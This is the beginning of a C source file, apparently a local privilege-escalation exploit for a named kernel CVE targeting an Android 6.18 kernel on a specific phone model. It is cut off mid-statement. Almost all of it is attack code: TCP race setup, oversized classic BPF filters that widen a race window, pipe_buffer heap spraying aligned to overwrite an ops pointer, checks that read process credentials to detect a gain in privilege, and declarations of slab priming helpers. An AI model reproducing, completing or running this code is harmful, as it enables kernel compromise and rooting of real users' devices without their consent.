/*
 * CVE-2026-143204 — 6.18.21 race/leak/reclaim engine (profile driven).
 *
 * Target: 6.18.21-android17-5-g5489049a8442-ab16881216-4k (OnePlus 16 /
 * PYB110), app context (untrusted_app_34), uid 10523, seccomp=1.
 *
 * Mechanics follow the public research by Hyunwoo Kim (@v4bel); own
 * implementation (see NOTICE).
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <limits.h>
#include <linux/filter.h>
#include <linux/sock_diag.h>
#include <linux/tcp.h>
#include <net/if.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <grp.h>
#include <sys/prctl.h>
#include <time.h>
#include <unistd.h>
#include <sys/reboot.h>

#ifndef BPF_MAXINSNS
#define BPF_MAXINSNS 4096
#endif

#ifndef IP_MINTTL
#define IP_MINTTL 21
#endif

#define CBPF_HOT_INSNS 4082U
#define CBPF_PAY_OFFSET_INSNS 2048U
static unsigned int lab_filter_len = 4096U;
static void (*distinct_dual_prefill_hook)(int cpu);
static void (*distinct_dual_flush_hook)(void);
static unsigned char *lab_old_payload;
static size_t lab_old_payload_len;
static unsigned int lab_old_delay_us;
static unsigned int lab_port_shift;
#define LOST_LEN 96U
#define OOO_LEN 64U
#define PIPE_FILL_LEN 8193U
#define EXPECTED_PIPE_CAPACITY 65536
#define MAX_PIPE_COUNT 8192U
#define FD_RESERVE 48U
#define GLOBAL_RUNTIME_SEC 240U
#define CONNECT_TIMEOUT_MS 500U
#define LANE_CONNECT_TIMEOUT_MS 15U
#define BARRIER_TIMEOUT_MS 2000U
#define RETRANSMIT_TIMEOUT_MS 30000U
#define RACE_DELAY_US 8U

struct pair {
	int tx;
	int rx;
};

struct pipe_buffer_layout {
	void *page;
	uint32_t offset;
	uint32_t len;
	const void *ops;
	uint32_t flags;
	unsigned long private_value;
};

_Static_assert(sizeof(void *) == 8, "this probe targets the x86-64 guest");
_Static_assert(sizeof(struct pipe_buffer_layout) == 40,
	       "unexpected x86-64 pipe_buffer size");
_Static_assert(2U * sizeof(struct pipe_buffer_layout) +
	       offsetof(struct pipe_buffer_layout, ops) == LOST_LEN,
	       "L length must align B with pipe_buffer[2].ops");

struct cred_snapshot {
	unsigned int uid[4];
	unsigned int gid[4];
	uint64_t cap_inh;
	uint64_t cap_prm;
	uint64_t cap_eff;
	uint64_t cap_bnd;
	uint64_t cap_amb;
	bool have_uid;
	bool have_gid;
	bool have_cap_inh;
	bool have_cap_prm;
	bool have_cap_eff;
	bool have_cap_bnd;
	bool have_cap_amb;
};

struct aux_sender_arg {
	struct pair *pair;
	int cpu;
};

static uint64_t global_deadline_ns;
static volatile sig_atomic_t interrupted;

static inline void cpu_relax_local(void)
{
#if defined(__x86_64__) || defined(__i386__)
	__asm__ __volatile__("pause" ::: "memory");
#else
	atomic_signal_fence(memory_order_seq_cst);
#endif
}

static uint64_t monotonic_ns(void)
{
	struct timespec now;

	if (clock_gettime(CLOCK_MONOTONIC, &now) != 0) {
		perror("clock_gettime");
		exit(EXIT_FAILURE);
	}
	return (uint64_t)now.tv_sec * UINT64_C(1000000000) +
	       (uint64_t)now.tv_nsec;
}

static uint64_t deadline_after_ms(unsigned int milliseconds)
{
	uint64_t local = monotonic_ns() +
		(uint64_t)milliseconds * UINT64_C(1000000);

	return local < global_deadline_ns ? local : global_deadline_ns;
}

static bool stopping(void)
{
	return interrupted != 0 || monotonic_ns() >= global_deadline_ns;
}

static void signal_handler(int signal_number)
{
	(void)signal_number;
	interrupted = 1;
}

static void install_signal_handlers(void)
{
	struct sigaction action;

	memset(&action, 0, sizeof(action));
	action.sa_handler = signal_handler;
	sigemptyset(&action.sa_mask);
	if (sigaction(SIGALRM, &action, NULL) != 0 ||
	    sigaction(SIGINT, &action, NULL) != 0 ||
	    sigaction(SIGTERM, &action, NULL) != 0) {
		perror("sigaction");
		exit(EXIT_FAILURE);
	}
	action.sa_handler = SIG_IGN;
	if (sigaction(SIGPIPE, &action, NULL) != 0) {
		perror("sigaction(SIGPIPE)");
		exit(EXIT_FAILURE);
	}
}

static int parse_status_hex(const char *line, const char *prefix,
			    uint64_t *value)
{
	const char *number;
	char *end = NULL;
	unsigned long long parsed;

	if (strncmp(line, prefix, strlen(prefix)) != 0)
		return 0;
	number = line + strlen(prefix);
	errno = 0;
	parsed = strtoull(number, &end, 16);
	if (errno != 0 || end == number)
		return -1;
	*value = (uint64_t)parsed;
	return 1;
}

static int read_credentials(struct cred_snapshot *credentials)
{
	FILE *status;
	char line[256];

	memset(credentials, 0, sizeof(*credentials));
	status = fopen("/proc/self/status", "re");
	if (status == NULL)
		return -1;
	while (fgets(line, sizeof(line), status) != NULL) {
		int parsed;

		if (sscanf(line, "Uid:%u%u%u%u", &credentials->uid[0],
			   &credentials->uid[1], &credentials->uid[2],
			   &credentials->uid[3]) == 4) {
			credentials->have_uid = true;
			continue;
		}
		if (sscanf(line, "Gid:%u%u%u%u", &credentials->gid[0],
			   &credentials->gid[1], &credentials->gid[2],
			   &credentials->gid[3]) == 4) {
			credentials->have_gid = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapInh:", &credentials->cap_inh);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_inh = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapPrm:", &credentials->cap_prm);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_prm = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapEff:", &credentials->cap_eff);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_eff = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapBnd:", &credentials->cap_bnd);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_bnd = true;
			continue;
		}
		parsed = parse_status_hex(line, "CapAmb:", &credentials->cap_amb);
		if (parsed != 0) {
			if (parsed < 0)
				goto malformed;
			credentials->have_cap_amb = true;
		}
	}
	if (ferror(status) != 0)
		goto malformed;
	fclose(status);
	if (!credentials->have_uid || !credentials->have_gid ||
	    !credentials->have_cap_inh || !credentials->have_cap_prm ||
	    !credentials->have_cap_eff || !credentials->have_cap_bnd ||
	    !credentials->have_cap_amb) {
		errno = EPROTO;
		return -1;
	}
	return 0;

malformed:
	fclose(status);
	errno = EPROTO;
	return -1;
}

static bool credentials_are_safe(const struct cred_snapshot *credentials)
{
	const uint64_t full_bounding_set = UINT64_C(0x1ffffffffff);
	unsigned int i;

	(void)full_bounding_set;
	for (i = 0; i < 4; i++) {
		if (credentials->uid[i] == 0U || credentials->gid[i] == 0U)
			return false;
	}
	return credentials->cap_inh == 0 && credentials->cap_prm == 0 &&
	       credentials->cap_eff == 0 &&
	       credentials->cap_amb == 0;
}

static int check_inherited_fds(void)
{
	bool standard_seen[3] = { false, false, false };
	unsigned int extra = 0U;
	struct dirent *entry;
	DIR *directory;
	int scan_fd;
	int saved = 0;

	directory = opendir("/proc/self/fd");
	if (directory == NULL)
		return errno;
	scan_fd = dirfd(directory);
	if (scan_fd < 0) {
		saved = errno != 0 ? errno : EIO;
		goto out;
	}
	errno = 0;
	while ((entry = readdir(directory)) != NULL) {
		char *end = NULL;
		long descriptor;

		if (entry->d_name[0] == '.')
			continue;
		errno = 0;
		descriptor = strtol(entry->d_name, &end, 10);
		if (errno != 0 || end == entry->d_name || *end != '\0' ||
		    descriptor < 0 || descriptor > INT_MAX) {
			saved = EPROTO;
			goto out;
		}
		if ((int)descriptor == scan_fd)
			continue;
		if (descriptor <= 2) {
			standard_seen[descriptor] = true;
			continue;
		}
		extra++;
	}
	if (errno != 0) {
		saved = errno;
		goto out;
	}
	if (!standard_seen[0] || !standard_seen[1] || !standard_seen[2])
		saved = EBADF;
out:
	if (closedir(directory) != 0 && saved == 0)
		saved = errno != 0 ? errno : EIO;
	return saved;
}

static int check_initial_namespaces(void)
{
	static const struct {
		const char *name;
		ino_t inode;
	} expected[] = {
		{ "user", (ino_t)4026531837U },
		{ "net", (ino_t)4026531833U },
	};
	struct stat self_namespace;
	char self_path[64];
	unsigned int i;

	for (i = 0; i < sizeof(expected) / sizeof(expected[0]); i++) {
		if (snprintf(self_path, sizeof(self_path), "/proc/self/ns/%s",
			     expected[i].name) >= (int)sizeof(self_path))
			return ENAMETOOLONG;
		if (stat(self_path, &self_namespace) != 0)
			return errno != 0 ? errno : EIO;
		if (self_namespace.st_ino != expected[i].inode)
			return EPERM;
	}
	return 0;
}

static int check_loopback_up(void)
{
	struct if_nameindex *interfaces;
	struct if_nameindex *entry;
	struct ifreq request;
	unsigned int interface_count = 0;
	bool found_loopback = false;
	int descriptor;
	int saved;

	interfaces = if_nameindex();
	if (interfaces == NULL)
		return errno != 0 ? errno : EIO;
	for (entry = interfaces; entry->if_index != 0 && entry->if_name != NULL;
	     entry++) {
		interface_count++;
		if (strcmp(entry->if_name, "lo") == 0)
			found_loopback = true;
	}
	if_freenameindex(interfaces);
	(void)interface_count;
	if (!found_loopback)
		return ENETUNREACH;

	descriptor = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (descriptor < 0)
		return errno;
	memset(&request, 0, sizeof(request));
	(void)snprintf(request.ifr_name, sizeof(request.ifr_name), "lo");
	if (ioctl(descriptor, SIOCGIFFLAGS, &request) != 0) {
		saved = errno;
		close(descriptor);
		return saved;
	}
	close(descriptor);
	if ((request.ifr_flags & IFF_LOOPBACK) == 0 ||
	    (request.ifr_flags & IFF_UP) == 0)
		return ENETDOWN;
	return 0;
}

static int pin_current_thread(int cpu)
{
	cpu_set_t set;

	if (getenv("UAR_NO_PIN"))
		return cpu >= 0 ? 0 : EINVAL;
	if (cpu < 0)
		return EINVAL;
	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	if (sched_setaffinity(0, sizeof(set), &set) != 0)
		return errno;
	return 0;
}

/* Honor's vendor scheduler hook silently ignores sched_setaffinity() for
 * app uids >= 10000 (returns 0 but the task mask stays 0-7).  Detect that
 * once so the leak/decoy code can use CPU-spread worker pools instead of
 * assuming a pin actually took effect. */
static bool affinity_effective(void)
{
	static int cached = -1;
	cpu_set_t original, one, got;

	if (getenv("UAR_FORCE_SPREAD"))
		return false;
	if (cached >= 0)
		return cached != 0;
	if (sched_getaffinity(0, sizeof(original), &original) != 0) {
		cached = 0;
		return false;
	}
	CPU_ZERO(&one);
	CPU_SET(0, &one);
	if (sched_setaffinity(0, sizeof(one), &one) != 0) {
		cached = 0;
		return false;
	}
	CPU_ZERO(&got);
	if (sched_getaffinity(0, sizeof(got), &got) == 0 &&
	    CPU_COUNT(&got) == 1 && CPU_ISSET(0, &got))
		cached = 1;
	else
		cached = 0;
	(void)sched_setaffinity(0, sizeof(original), &original);
	return cached != 0;
}

static struct sock_filter filter_instruction(uint16_t code, uint8_t jt,
					      uint8_t jf, uint32_t k)
{
	struct sock_filter instruction;

	instruction.code = code;
	instruction.jt = jt;
	instruction.jf = jf;
	instruction.k = k;
	return instruction;
}

static int attach_hot_filter(int descriptor,
			     const struct sock_filter *filter)
{
	struct sock_fprog program = {
		.len = (unsigned short)lab_filter_len,
		.filter = (struct sock_filter *)(uintptr_t)filter,
	};

	if (setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER, &program,
		       sizeof(program)) != 0)
		return errno;
	return 0;
}

static int detach_filter(int descriptor)
{
	int zero = 0;

	if (setsockopt(descriptor, SOL_SOCKET, SO_DETACH_FILTER, &zero,
		       sizeof(zero)) != 0)
		return errno;
	return 0;
}

static int set_integer_option(int descriptor, int level, int option,
			      int value)
{
	if (setsockopt(descriptor, level, option, &value, sizeof(value)) != 0)
		return errno;
	return 0;
}

static int connect_until(int descriptor, const struct sockaddr *address,
			 socklen_t address_length, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int result = connect(descriptor, address, address_length);

		if (result == 0 || (result < 0 && errno == EISCONN))
			return 0;
		if (result < 0 && errno != EINPROGRESS && errno != EALREADY &&
		    errno != EINTR)
			return errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		if (++attempts >= 8U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd poll_descriptor = {
			.fd = descriptor,
			.events = POLLOUT,
		};
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int socket_error = 0;
		socklen_t error_length = sizeof(socket_error);

		if (interrupted != 0 || now >= deadline_ns)
			return ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&poll_descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return errno;
		}
		if (result == 0)
			return ETIMEDOUT;
		if (getsockopt(descriptor, SOL_SOCKET, SO_ERROR, &socket_error,
			       &error_length) != 0)
			return errno;
		return socket_error;
	}
}

static int accept_until(int listener, uint64_t deadline_ns)
{
	unsigned int attempts = 0;

	for (;;) {
		int descriptor = accept4(listener, NULL, NULL,
					 SOCK_NONBLOCK | SOCK_CLOEXEC);

		if (descriptor >= 0)
			return descriptor;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return -ETIMEDOUT;
		if (++attempts >= 8U)
			break;
		cpu_relax_local();
	}
	for (;;) {
		struct pollfd descriptor = { .fd = listener, .events = POLLIN };
		uint64_t now = monotonic_ns();
		int timeout;
		int result;
		int accepted;

		if (interrupted != 0 || now >= deadline_ns)
			return -ETIMEDOUT;
		timeout = (int)((deadline_ns - now + UINT64_C(999999)) /
				UINT64_C(1000000));
		if (timeout < 1)
			timeout = 1;
		result = poll(&descriptor, 1, timeout);
		if (result < 0) {
			if (errno == EINTR)
				continue;
			return -errno;
		}
		if (result == 0)
			return -ETIMEDOUT;
		accepted = accept4(listener, NULL, NULL,
				   SOCK_NONBLOCK | SOCK_CLOEXEC);
		if (accepted >= 0)
			return accepted;
		if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)
			return -errno;
	}
}

static int make_listener(const struct sock_filter *filter, bool deferred,
			 struct sockaddr_in *bound_address)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(*bound_address);
	int descriptor;
	int error_number;
	int one = 1;

	descriptor = socket(AF_INET,
			    SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (descriptor < 0)
		return -errno;
	if (setsockopt(descriptor, SOL_SOCKET, SO_REUSEADDR, &one,
		       sizeof(one)) != 0 ||
	    setsockopt(descriptor, IPPROTO_TCP, TCP_NODELAY, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		goto failure;
	}
	if (deferred &&
	    setsockopt(descriptor, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one,
		       sizeof(one)) != 0) {
		error_number = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	if (bind(descriptor, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(descriptor, 64) != 0) {
		error_number = errno;
		goto failure;
	}
	if (filter != NULL) {
		error_number = attach_hot_filter(descriptor, filter);
		if (error_number != 0)
			goto failure;
	}
	if (getsockname(descriptor, (struct sockaddr *)bound_address,
			&address_length) != 0) {
		error_number = errno;
		goto failure;
	}
	return descriptor;

failure:
	close(descriptor);
	return -error_number;
}

static int make_aux_pair(const struct sock_filter *filter, struct pair *pair)
{
	struct sockaddr_in address;
	int listener;
	int error_number;
	int accepted;

	pair->tx = -1;
	pair->rx = -1;
	listener = make_listener(NULL, false, &address);
	if (listener < 0)
		return -listener;
	pair->tx = socket(AF_INET,
			  SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (pair->tx < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = connect_until(pair->tx, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		error_number = -accepted;
		goto failure;
	}
	pair->rx = accepted;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	error_number = attach_hot_filter(pair->rx, filter);
	if (error_number != 0)
		goto failure;
	close(listener);
	return 0;

failure:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	close(listener);
	pair->rx = -1;
	pair->tx = -1;
	return error_number;
}

static int send_once(int descriptor, const void *data, size_t length)
{
	ssize_t sent;

	do {
		sent = send(descriptor, data, length, MSG_DONTWAIT | MSG_NOSIGNAL);
	} while (sent < 0 && errno == EINTR && !stopping());
	if (sent == (ssize_t)length)
		return 0;
	return sent < 0 ? errno : EIO;
}

static void busy_wait_us(unsigned int microseconds)
{
	uint64_t end = monotonic_ns() +
		(uint64_t)microseconds * UINT64_C(1000);

	if (end > global_deadline_ns)
		end = global_deadline_ns;
	while (interrupted == 0 && monotonic_ns() < end)
		cpu_relax_local();
}

static int read_ooo_packets(int descriptor, unsigned int *packets)
{
	struct tcp_info information;
	socklen_t size = sizeof(information);

	memset(&information, 0, sizeof(information));
	if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
		       &size) != 0)
		return errno;
	*packets = information.tcpi_rcv_ooopack;
	return 0;
}

static int read_socket_meminfo(int descriptor, unsigned int *rmem_bytes,
			       unsigned int *backlog_bytes)
{
	uint32_t information[SK_MEMINFO_VARS];
	socklen_t size = sizeof(information);

	memset(information, 0, sizeof(information));
	if (getsockopt(descriptor, SOL_SOCKET, SO_MEMINFO, information,
		       &size) != 0)
		return errno;
	if (size < (SK_MEMINFO_BACKLOG + 1U) * sizeof(information[0]))
		return EPROTO;
	*rmem_bytes = information[SK_MEMINFO_RMEM_ALLOC];
	*backlog_bytes = information[SK_MEMINFO_BACKLOG];
	return 0;
}

static uint32_t socket_wmem_alloc(int descriptor)
{
	uint32_t information[SK_MEMINFO_VARS];
	socklen_t size = sizeof(information);

	memset(information, 0, sizeof(information));
	if (getsockopt(descriptor, SOL_SOCKET, SO_MEMINFO, information,
		       &size) != 0)
		return UINT32_MAX;
	if (size < (SK_MEMINFO_WMEM_ALLOC + 1U) * sizeof(information[0]))
		return UINT32_MAX;
	return information[SK_MEMINFO_WMEM_ALLOC];
}

static int wait_for_queued_bytes(int descriptor, int required,
				 uint64_t deadline_ns, int *last_value)
{
	for (;;) {
		int queued = 0;

		if (ioctl(descriptor, FIONREAD, &queued) != 0)
			return errno;
		*last_value = queued;
		if (queued >= required)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(1000);
	}
}

static int consume_exact(int descriptor, size_t length)
{
	unsigned char buffer[LOST_LEN];
	size_t offset = 0;

	if (length > sizeof(buffer))
		return EINVAL;
	while (offset < length) {
		ssize_t received = recv(descriptor, buffer + offset,
					length - offset, MSG_DONTWAIT);

		if (received > 0) {
			offset += (size_t)received;
			continue;
		}
		if (received < 0 && errno == EINTR)
			continue;
		return received < 0 ? errno : ECONNRESET;
	}
	return 0;
}

static int wait_for_all_acked(int descriptor, uint64_t deadline_ns,
			      unsigned int *last_unacked)
{
	for (;;) {
		struct tcp_info information;
		socklen_t size = sizeof(information);

		memset(&information, 0, sizeof(information));
		if (getsockopt(descriptor, IPPROTO_TCP, TCP_INFO, &information,
			       &size) != 0)
			return errno;
		*last_unacked = information.tcpi_unacked;
		if (information.tcpi_unacked == 0)
			return 0;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		usleep(100);
	}
}

static unsigned int pipe_budget_from_rlimit(void)
{
	struct rlimit limit;
	uint64_t descriptors;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return 0;
	if (limit.rlim_cur < limit.rlim_max) {
		limit.rlim_cur = limit.rlim_max;
		if (setrlimit(RLIMIT_NOFILE, &limit) != 0)
			return 0;
	}
	descriptors = limit.rlim_cur == RLIM_INFINITY ?
		UINT64_C(1000000) : (uint64_t)limit.rlim_cur;
	if (descriptors <= FD_RESERVE)
		return 0;
	descriptors = (descriptors - FD_RESERVE) / 2U;
	if (descriptors > MAX_PIPE_COUNT)
		descriptors = MAX_PIPE_COUNT;
	return (unsigned int)descriptors;
}

static unsigned int create_pipes(int (*pipes)[2], unsigned int requested)
{
	unsigned int made = 0;

	while (made < requested && !stopping()) {
		int capacity;

		if (pipe2(pipes[made], O_CLOEXEC) != 0)
			break;
		capacity = fcntl(pipes[made][1], F_GETPIPE_SZ);
		if (capacity != EXPECTED_PIPE_CAPACITY) {
			close(pipes[made][0]);
			close(pipes[made][1]);
			break;
		}
		made++;
	}
	return made;
}

int leak_fill_one_pipe(int fd);
static uint64_t leak_user_page_value;
static volatile int lab_leak_hazardous;

static unsigned int fill_pipes(int (*pipes)[2], unsigned int made)
{
	unsigned int filled = 0;
	unsigned int i;

	for (i = 0; i < made && !stopping(); i++) {
		if (leak_fill_one_pipe(pipes[i][1]) != 0)
			break;
		filled++;
	}
	return filled;
}

#include <linux/futex.h>
#include <sys/syscall.h>
#define DISTINCT_MAX_ATTEMPTS 32U
#define DISTINCT_DEFAULT_ATTEMPTS 8U
#define DISTINCT_DEFAULT_DELAY_US 8U
#define DISTINCT_DEFAULT_LEAD_NS 10000U
#define DISTINCT_DEFAULT_Q_LAG_NS 0U
#define DISTINCT_DEFAULT_V_LAG_NS 0U
#define DISTINCT_PAY_OFFSETS 3900U
#define DISTINCT_BASE_PORT 20000U
#define DISTINCT_PORT_GAP 4096U
#define DISTINCT_FULL_PORT_SLOTS 40U
#define DISTINCT_FAST_CONNECTS 128U
#define DISTINCT_RETAIN_TIMEOUT_MS 65000
#define DISTINCT_FILTER_SLOT_MAX_X_DIVS \
	(CBPF_HOT_INSNS - DISTINCT_PAY_OFFSETS - 3U)
#define DISTINCT_MAX_X_DIVS 134U
#define DISTINCT_DEFAULT_X_DIVS 95U
_Static_assert(DISTINCT_MAX_X_DIVS <= DISTINCT_FILTER_SLOT_MAX_X_DIVS,
	       "DIV-X limit exceeds classic-BPF instruction slots");

_Static_assert(DISTINCT_BASE_PORT > 1024U,
	       "fixed race ports must be unprivileged");
_Static_assert(DISTINCT_BASE_PORT + DISTINCT_PORT_GAP +
	       (DISTINCT_FULL_PORT_SLOTS * 32U) + DISTINCT_MAX_ATTEMPTS <
	       32768U,
	       "all full-chain race ports must stay below ephemeral range");

struct distinct_config {
	unsigned int attempts;
	unsigned int delay_us;
	unsigned int lead_ns;
	unsigned int q_lag_ns;
	unsigned int v_lag_ns;
	unsigned int x_divs;
	unsigned int port_offset;
};

struct distinct_old_arg {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int armed;
	atomic_int done;
	atomic_int error;
	atomic_int storm_armed;
	uint64_t storm_expire_ns;
	uint16_t port;
	int cpu;
	int fd;
	uint64_t send_start_ns;
	uint64_t send_end_ns;
	atomic_int mb_start;
	atomic_ulong mb_count;
	atomic_ulong mp_count;
	atomic_int mb_helper_ready;
	atomic_int mb_helper_error;
	atomic_int mb_stop;
};

struct distinct_dual_lane {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int done;
	struct sockaddr_in6 destination;
	struct distinct_old_arg *old;
	uint64_t start_ns;
	uint64_t deadline_ns;
	int fd;
	int cpu;
	int actual_cpu;
	bool sender;
	bool l_done;
	bool v_done;
	bool l_before_v;
	bool peer_inflight_at_v;
	bool peer_inflight_sampled;
	int first_connect_errno;
	int final_error;
	ssize_t early_l;
	ssize_t early_v;
	ssize_t late_l;
	ssize_t late_v;
	uint64_t connect_start_ns;
	uint64_t connect_return_ns;
	uint64_t connected_ns;
	uint64_t v_send_ns;
	int accepted_fd;
	bool listener_mode;
};

struct decoy_set;

struct distinct_aux_arg {
	struct pair *pair;
	struct decoy_set *decoys;
	atomic_int ready;
	atomic_int l_done;
	atomic_int phase;
	atomic_int b_done;
	atomic_int release;
	atomic_int error;
	atomic_int q_closed;
	atomic_int q_worker_done;
	pid_t tid;
	int cpu;
	int b_cpu;
	int close_fd;
	atomic_int delegate_b;
};

struct distinct_race_result {
	int victim_fd;
	int q_fd;
	int old_fd;
	unsigned int attempt;
	unsigned int victim_ooo;
	struct {
		int victim_fd;
		int q_fd;
		int old_fd;
	} held[DISTINCT_MAX_ATTEMPTS];
	unsigned int held_count;
	int q_lane_cpu;
	bool hazardous;
	bool quarantine_required;
};

static _Noreturn void distinct_quarantine(const char *reason, bool success);
static void pause_retain(const char *why);
static int diag_prepurge(int victim_fd, int stage_kind, unsigned int slot,
			 unsigned int attempt);
static void keeper_hold_fd(int fd);
static int keeper_hold_fds(const int *fds, unsigned int count);
static int full_prime_fclone_slab(int cpu);
static bool shell_slab_gate_enabled(void);
static bool keeper_available(void);

static int distinct_futex_wait(atomic_int *word, int expected)
{
	struct timespec timeout = { .tv_sec = 0, .tv_nsec = 10000000 };
	int *address = (int *)(void *)word;

	if (syscall(SYS_futex, address, FUTEX_WAIT_PRIVATE, expected, &timeout,
		    NULL, 0) == 0)
		return 0;
	if (errno == EAGAIN || errno == EINTR || errno == ETIMEDOUT)
		return 0;
	return errno;
}

static void distinct_futex_wake(atomic_int *word)
{
	int *address = (int *)(void *)word;

	(void)syscall(SYS_futex, address, FUTEX_WAKE_PRIVATE, INT_MAX, NULL,
		      NULL, 0);
}

static bool distinct_wait_nonzero(atomic_int *word, uint64_t deadline_ns)
{
	while (atomic_load_explicit(word, memory_order_acquire) == 0) {
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static void distinct_choose_cpus(int *old_cpu, int *morph_cpu,
				 int *v_cpu, int *q_cpu,
				 unsigned int *count)
{
	cpu_set_t allowed;
	int cpu;

	*old_cpu = -1;
	*morph_cpu = -1;
	*v_cpu = -1;
	*q_cpu = -1;
	*count = 0;
	CPU_ZERO(&allowed);
	if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0)
		return;
	for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		if (!CPU_ISSET(cpu, &allowed))
			continue;
		if (*old_cpu < 0)
			*old_cpu = cpu;
		else if (*morph_cpu < 0)
			*morph_cpu = cpu;
		else if (*v_cpu < 0)
			*v_cpu = cpu;
		else if (*q_cpu < 0)
			*q_cpu = cpu;
		(*count)++;
	}
}

static struct sock_filter *distinct_build_hot_filter(unsigned int x_divs)
{
	struct sock_filter *program;
	size_t index = 0;
	size_t jump_over_hot;
	size_t classifier;
	unsigned int remaining;
	unsigned int i;

	program = calloc(BPF_MAXINSNS, sizeof(*program));
	if (program == NULL)
		return NULL;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_ABS,
						  0, 0, 12);
	program[index++] = filter_instruction(BPF_ALU | BPF_RSH | BPF_K,
						  0, 0, 4);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 2);
	program[index++] = filter_instruction(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_LEN,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JGT | BPF_X,
						  1, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  1, 0, (uint32_t)'P');
	jump_over_hot = index++;

	remaining = CBPF_HOT_INSNS - 1U;
	for (i = 0; i < DISTINCT_PAY_OFFSETS; i++)
		program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_ABS,
							  0, 0, SKF_AD_OFF +
							  SKF_AD_PAY_OFFSET);
	remaining -= DISTINCT_PAY_OFFSETS;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	remaining--;
	if (x_divs != 0U) {
		program[index++] = filter_instruction(BPF_LDX | BPF_IMM,
						  0, 0, 1);
		remaining--;
		for (i = 0; i < x_divs; i++)
			program[index++] = filter_instruction(
				BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
		remaining -= x_divs;
	}
	for (i = 0; i < remaining; i++)
		program[index++] = filter_instruction(BPF_ALU | BPF_MOD | BPF_K,
							  0, 0, UINT32_MAX);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 16);
	program[index++] = filter_instruction(BPF_RET | BPF_A, 0, 0, 0);

	classifier = index;
	if (classifier <= jump_over_hot + 1U ||
	    classifier - jump_over_hot - 1U > UINT32_MAX)
		goto malformed;
	program[jump_over_hot] = filter_instruction(BPF_JMP | BPF_JA, 0, 0,
		(uint32_t)(classifier - jump_over_hot - 1U));
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  0, 1, (uint32_t)'L');
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
